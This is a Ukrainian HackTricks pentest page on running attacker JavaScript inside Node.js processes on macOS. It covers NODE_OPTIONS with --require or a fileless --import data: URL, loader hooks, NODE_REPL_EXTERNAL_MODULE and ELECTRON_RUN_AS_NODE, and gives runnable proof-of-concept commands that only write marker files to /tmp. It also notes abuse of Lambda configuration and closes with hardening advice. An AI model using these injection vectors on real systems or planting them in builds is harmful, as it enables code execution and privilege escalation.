# <span class="translation-source-anchor" id="macos-nodejs-applications-injection"></span>Ін’єкція в застосунки Node.js на macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Огляд

Якщо зловмисник може контролювати середовище процесу, який зрештою запускає **Node.js** (безпосередньо бінарний файл `node` або будь-яку CLI-утиліту на Node, як-от `npm`, `npx`, `yarn`, `pnpm`, `eslint`, `tsc`, `next`, …), кілька змінних середовища змушують середовище виконання **завантажувати й виконувати JavaScript, контрольований зловмисником, до запуску цільової програми**. Це примітив виконання коду, еквівалентний сімействам `PERL5OPT`/`RUBYOPT`/`_JAVA_OPTIONS` для інших середовищ виконання.

Попередньо завантажений код виконується **у тому самому процесі** з тим самим uid, середовищем, файловими дескрипторами та правами, що й у жертви, тож це зручний вектор ін’єкції/підвищення привілеїв, коли процес із вищими привілеями запускає Node зі успадкованим середовищем або середовищем, на яке впливає зловмисник.

## <span class="translation-source-anchor" id="node_options----require-file-backed"></span>`NODE_OPTIONS` — `--require` (із файлу)

`NODE_OPTIONS` обробляється так, ніби його вміст — це додаткові прапорці командного рядка. `--require` (`-r`) попередньо завантажує модуль CommonJS **до** точки входу, тому його код верхнього рівня виконується першим.<sup>[[1]](#references)</sup>

```bash
# Target script
echo "console.log('target script ran')" > /tmp/victim.js

# Attacker-controlled preload module
echo "require('fs').writeFileSync('/tmp/node-require-executed','x'); console.log('[require preload]')" > /tmp/preload.js

NODE_OPTIONS="--require /tmp/preload.js" node /tmp/victim.js
# [require preload]
# target script ran
```

## <span class="translation-source-anchor" id="node_options----import-with-a-data-url-fileless"></span>`NODE_OPTIONS` — `--import` з URL `data:` (без файлу)

Починаючи з **Node 20.6** , `--import` приймає URL `data:text/javascript,<code>`, що дає змогу попередньо завантажити JavaScript ES-модуля **безпосередньо, без файлу на диску та каталогу модулів**. Код має бути **повністю закодований для URL** (звичайний пробіл або `#` обрізає URL data та спричиняє `SyntaxError`).<sup>[[1]](#references)[[2]](#references)</sup>

```bash
# Build a fully URL-encoded data: URL payload
node -e 'const js="import(\"fs\").then(f=>f.writeFileSync(\"/tmp/node-import-executed\",\"x\"));console.log(\"[import preload]\")"; console.log("data:text/javascript,"+encodeURIComponent(js))' > /tmp/dataurl.txt

NODE_OPTIONS="--import $(cat /tmp/dataurl.txt)" node /tmp/victim.js
# [import preload]
# target script ran
```

Цей прийом зловживання застосовували в хмарі, наприклад, додаючи `NODE_OPTIONS` до конфігурації функції AWS Lambda (`lambda:UpdateFunctionConfiguration`; дозвіл `iam:PassRole` не потрібен), щоб виконати код із роллю виконання.

> [!TIP]
> `NODE_OPTIONS` **не може** безпосередньо запускати код: прапорці на кшталт `--eval`/`-e`, `-p` або шлях до скрипту явно заборонені (`node: --eval is not allowed in NODE_OPTIONS`). Натомість використовуйте `--require`/`--import`, щоб указати код.

## <span class="translation-source-anchor" id="node_options--custom-loaders--other-startup-flags"></span>`NODE_OPTIONS` — власні завантажувачі та інші прапорці запуску

`NODE_OPTIONS` також підтримує інші прапорці, що впливають на запуск і мають побічний ефект у вигляді виконання коду зловмисника, наприклад хук завантажувача ESM:

```bash
# Node >= 20.6 (loader hooks run in a separate thread)
NODE_OPTIONS="--import ./hooks.mjs" node app.mjs
# Older Node
NODE_OPTIONS="--experimental-loader ./hooks.mjs" node app.mjs
```

Будь-який засіб запуску на Node, що створює дочірній процес `node`, зазвичай **передає далі `NODE_OPTIONS`**, тож одноразове впровадження може вплинути на весь ланцюжок інструментів (`npm run …`, `npx`, засоби збирання, засоби запуску тестів, мовні сервери).

## `NODE_REPL_EXTERNAL_MODULE`

Коли Node запускає **інтерактивну REPL** , він завантажує модуль, указаний у `NODE_REPL_EXTERNAL_MODULE`, і виконує його код верхнього рівня. Це корисно, коли жертва запускає інтерактивну оболонку `node`/`node -i` (інструменти розробки, консолі обслуговування).<sup>[[3]](#references)</sup>

```bash
echo "require('fs').writeFileSync('/tmp/node-repl-executed','x'); module.exports={};" > /tmp/replmod.js
printf '.exit\n' | NODE_REPL_EXTERNAL_MODULE=/tmp/replmod.js node -i
ls -la /tmp/node-repl-executed
```

> [!WARNING]
> `NODE_REPL_EXTERNAL_MODULE` навмисно **ігнорується** , коли для запуску дочірнього процесу використовується захист [`kDisableNodeOptionsEnv`](https://nodejs.org/api/cli.html), але запущена безпосередньо інтерактивна REPL його враховує.

## Electron (`ELECTRON_RUN_AS_NODE`)

Застосунки Electron знову відкривають доступ до всього середовища виконання Node, якщо їх запустити з **`ELECTRON_RUN_AS_NODE=1`**; тоді всі описані вище вектори `NODE_OPTIONS` діють на бінарний файл Electron (часто підписаний/із відповідними правами). Див.:

{{#ref}}
macos-electron-applications-injection.md
{{#endref}}

## <span class="translation-source-anchor" id="other-js-runtimes"></span>Інші середовища виконання JavaScript

- **Bun** читає `NODE_OPTIONS` для сумісності й підтримує власний прапорець `--preload` (налаштовується через `bunfig.toml`).
- **Deno** не враховує `NODE_OPTIONS`; натомість потрібні явні прапорці (`--import`, `--preload`), тому успадкований `NODE_OPTIONS` для нього не становить загрози.

Завжди перевіряйте точну версію середовища виконання, оскільки допустимі прапорці змінюються від випуску до випуску.

## <span class="translation-source-anchor" id="hardening"></span>Захист

- Перед запуском Node з контексту з вищими привілеями видаляйте з оточення `NODE_OPTIONS`, `NODE_REPL_EXTERNAL_MODULE` і `ELECTRON_RUN_AS_NODE`; запускайте дочірні процеси з очищеним оточенням.
- Можливість задавати оточення цільового процесу (впровадження конфігурації, `launchd`/`launchctl setenv`, plist/`EnvironmentVariables`, змінні CI, конфігурація Lambda/контейнера) слід вважати еквівалентною виконанню коду в будь-якому запущеному ним процесі Node.
- Відстежуйте запуск процесів із цими змінними так само, як [Shield](https://github.com/theevilbit/Shield) сповіщає про `ELECTRON_RUN_AS_NODE` і змінні впровадження dyld.

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Документація CLI Node.js — `NODE_OPTIONS`, `--require`, `--import`](https://nodejs.org/api/cli.html#node_optionsoptions)
- [2] [ESM у Node.js — `--import` і URL-адреси `data:`](https://nodejs.org/api/esm.html#data-imports)
- [3] [REPL у Node.js — `NODE_REPL_EXTERNAL_MODULE`](https://nodejs.org/api/repl.html#environment-variable-options)

{{#include ../../../banners/hacktricks-training.md}}
